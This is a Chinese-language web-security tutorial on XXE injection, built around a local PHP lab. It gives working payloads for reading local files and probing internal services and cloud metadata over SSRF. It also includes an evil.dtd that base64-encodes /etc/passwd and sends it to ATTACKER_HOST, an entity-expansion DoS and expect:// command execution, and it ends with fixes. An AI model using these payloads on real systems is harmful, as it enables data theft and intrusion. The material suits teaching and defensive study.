XXE 外部实体注入
========================================

本节导学
----------------------------------------
- 学完能做到：看懂一段 DTD 里三类实体分别在做什么，用外部实体读本地文件、做内网探测，在完全无回显时用外部 DTD 把内容带出来。
- 前置知识：XML 与 DTD 的语法（见 basic/web）、HTTP 与 DNS 外带的基本思路（见 vuln/ssrf）。
- 真实工作中的位置：XXE 出现在“接口收 XML”的地方——老式 WebService、SAML 断言、Office 文档解析、SVG 上传、报表导入。它常被当成“文件读取”，实际能一路打到内网。

原理
----------------------------------------
XML 允许用 DTD 定义实体，实体是一个可以反复引用的“名字”。当实体用 ``SYSTEM`` 关键字声明时，解析器会去指定位置读取内容再替换进来——这个位置可以是本地文件，也可以是一个 URL。解析器读文件、发请求时用的是服务器自己的权限，于是攻击者借它的手读文件、打内网。

类比：表格模板里有一栏叫“附件”，填的是“请到档案室第 3 号柜取”。填表的人只看到“附件已取回”的结果，而档案室的门是替你开的。

因果链：
1. 接口接收 XML，并用一个“会展开实体”的解析器解析（多数老版本默认如此）。
2. DTD 允许攻击者写在请求体里（DOCTYPE 由客户端提供）。
3. 实体可以指向 ``file://``、``http://``、``php://``、``expect://``。
4. 解析结果要么回显在响应里（有回显），要么只能靠外部 DTD 把内容转成一次出网请求（盲打）。

三类实体必须分清，这是后面所有 payload 的骨架：
- 内部实体：``<!ENTITY a "text">``，值写在文档内。
- 外部实体：``<!ENTITY a SYSTEM "file:///etc/passwd">``，值来自外部资源。
- 参数实体：``<!ENTITY % a SYSTEM "...">``，只能在 DTD 内部用 ``%a;`` 引用，是盲打的关键。

分类与判断
----------------------------------------
按回显分：
- 有回显：``&xxe;`` 展开后的内容出现在响应里。判据是响应里多出文件内容。
- 报错型：内容被拼进一个不存在的文件路径，靠错误信息带出来。判据是报错里出现文件内容片段。
- 盲型：响应不变，只能靠 OOB。判据是自己的服务器收到请求。

按可控面分：能控整个 XML 请求体（最好）、只能控某个字段的值（要试 XInclude）、只能控一个文件名或 URL（几乎打不动）。

按危害分：读文件、SSRF 探内网、拒绝服务（实体递归膨胀）、在特定扩展下命令执行（``expect://``）。

前置知识速查
----------------------------------------
1. DTD 结构：``<!DOCTYPE 根元素 [ 实体声明 ]>``，实体声明必须写在方括号内。
2. 引用方式：普通实体用 ``&名字;``，参数实体用 ``%名字;`` 且只能出现在 DTD 里。
3. 常用协议：``file:///etc/passwd``、``file:///c:/windows/win.ini``、``http://169.254.169.254/latest/meta-data/``、``php://filter/convert.base64-encode/resource=/etc/passwd``。
4. 外带三件套：自己的 HTTP 服务、一个 ``.dtd`` 文件、一个能看日志的终端；判断解析器是否展开实体，先发内部实体 ``<!ENTITY a "ok">`` 看 ``&a;`` 会不会变成 ok。

环境准备
----------------------------------------
起一个最小靶子，存成 ``xxe.php`` 文件。PHP 7.x 需要在代码里显式打开实体加载：

::

    <?php
    libxml_disable_entity_loader(false);
    $x = simplexml_load_string($_POST['xml'], 'SimpleXMLElement', LIBXML_NOENT);
    echo $x->name;
    ?>

启动靶子与外带服务：

::

    docker run -d --name xxe-lab -p PORT:80 -v "$PWD":/var/www/html php:7.4-apache
    python -m http.server ATTACKER_PORT     # 收 OOB 请求，日志里就能看到数据

判据：先发一个只含内部实体的请求，响应里能看到展开值，说明解析器会处理 DTD。

分步实操
----------------------------------------
Step 1：确认入口与实体展开
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：找到接收 XML 的地方，确认 DOCTYPE 能被带进去。

::

    POST /xxe.php HTTP/1.1
    Content-Type: application/xml

    <?xml version="1.0"?>
    <!DOCTYPE r [<!ENTITY a "ENTITY_OK">]>
    <r><name>&a;</name></r>

应看到：响应里出现 ``ENTITY_OK``。
判读：能展开就成功了一半。若被拒绝，试三件事：把 ``Content-Type`` 改成 ``text/xml``、去掉 XML 声明、把 DOCTYPE 换成 XInclude 的思路（见 Step 5）。

Step 2：读本地文件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把内部实体换成外部实体，指向文件系统。

::

    <?xml version="1.0"?>
    <!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <r><name>&xxe;</name></r>

Windows 目标：

::

    <!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>

应看到：``/etc/passwd`` 的内容出现在 ``<name>`` 里。
判读：读不到但实体被展开时，通常是文件不存在或权限不足；用 ``/etc/hostname``、``/proc/self/environ`` 这类必存在的文件试。

Step 3：用实体做 SSRF
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：外部实体不只能读文件，还能发 HTTP 请求。

::

    <!DOCTYPE r [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
    <r><name>&xxe;</name></r>

    <!DOCTYPE r [<!ENTITY xxe SYSTEM "http://127.0.0.1:6379/">]>

应看到：元数据内容被回显；或内网服务的响应/错误被带进响应体。
判读：这一步等价于一个只能发 GET、不能自定义头的 SSRF，能打内网面板与元数据，打不了需要特殊头的接口。

Step 4：盲打——用外部 DTD 外带
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：响应里看不到内容时，让解析器把内容变成一次出网请求。

先在自己的服务器放 ``evil.dtd``：

::

    <!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER_HOST/?d=%file;'>">
    %eval;
    %exfil;

再让靶子的请求加载这个 DTD：

::

    <?xml version="1.0"?>
    <!DOCTYPE r [<!ENTITY % dtd SYSTEM "http://ATTACKER_HOST/evil.dtd"> %dtd;]>
    <r><name>x</name></r>

应看到：``python -m http.server`` 的日志里出现 ``GET /?d=cm9vdDp4OjA6...``，把 ``d`` 的值 base64 解码就是文件内容。
判读：用 ``php://filter`` 编码是为了避开换行把 URL 截断；没有 php 过滤器时改用 FTP 外带，或退化成“报错型”——把内容拼进一个不存在的路径，让错误信息带出来。

Step 5：无法控 DOCTYPE 时的 XInclude
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：只能控某个字段的值、DOCTYPE 由服务端写死时，用 XInclude 从字段里发起包含。

::

    <r xmlns:xi="http://www.w3.org/2001/XInclude">
      <name><xi:include parse="text" href="file:///etc/passwd"/></name>
    </r>

应看到：字段位置被替换成文件内容。
判读：XInclude 只在解析器启用了 XInclude 支持时有效；它不需要 DOCTYPE，所以在“只过滤 DOCTYPE”的实现里特别好用。

Step 6：其他利用面
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：按目标环境换利用点。

::

    # 实体递归膨胀，测拒绝服务（只在自己环境里做）
    <!ENTITY a0 "dos"><!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;">
    <!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;">

    # 装了 expect 扩展时可直接执行命令
    <!ENTITY xxe SYSTEM "expect://id">

    # SVG 上传、docx/xlsx 解析、SAML 断言都是同一类入口

应看到：解析明显变慢（DoS）；或命令结果回显（expect）。
判读：``expect://`` 需要 PHP 的 expect 扩展，默认没有；DoS 只用于验证危害，别在共享环境里做。

验证与判读
----------------------------------------
成功的证据链：实体被展开（内部实体可见）→ 能指向外部资源（文件或 URL）→ 内容进入响应或进入我的日志。
失败时先查三件事：解析器是否禁用了外部实体（``LIBXML_NOENT`` 没传、libxml 2.9 以上默认不展开）、出网是否被禁、DTD 是否被过滤（改试 XInclude）。

常见坑
----------------------------------------
- 本地复现失败：PHP 8 起默认不加载外部实体，实验环境换 7.4 或显式传 ``LIBXML_NOENT``；回显里出现乱码则是二进制文件，用 ``php://filter`` 转 base64 再取。
- OOB 只收到 DTD 请求、收不到数据请求：``%file;`` 里的换行把 URL 断了，改用 base64 或 FTP。
- 参数实体写在文档体里报错：参数实体只能在 DTD 内引用；JSON 接口也别急着放弃，很多框架同时接受 XML，改 ``Content-Type: application/xml`` 再试。

练习
----------------------------------------
1. 用内部实体确认靶子会展开 DTD，再用外部实体读出 ``/etc/hostname``。
2. 构造一个实体，让靶子去请求 ``http://127.0.0.1:PORT/`` 并把响应带回来。
3. 写出完整的 ``evil.dtd``，把 ``/etc/passwd`` 以 base64 外带到你的服务，并从日志还原内容。
4. 在 DOCTYPE 被过滤的实现上，用 XInclude 读出同一个文件。
5. 给出三条修复措施，并说明哪一条能同时挡住有回显与盲打两种利用。

小结
----------------------------------------
原理是“DTD 的实体能指向外部资源，解析器替攻击者去读”，判据是“实体是否展开 + 内容是否回显”，动作是“确认展开 → 读文件 → SSRF → 外部 DTD 外带”。
修复主线：解析时禁用 DTD 与外部实体（``LIBXML_NONET`` 加默认不展开）、白名单校验、能不用 XML 就不用。

参考链接
----------------------------------------
- `PortSwigger XXE <https://portswigger.net/web-security/xxe>`_
- `OWASP XML External Entity Prevention Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html>`_
- `OWASP XXE 漏洞说明 <https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing>`_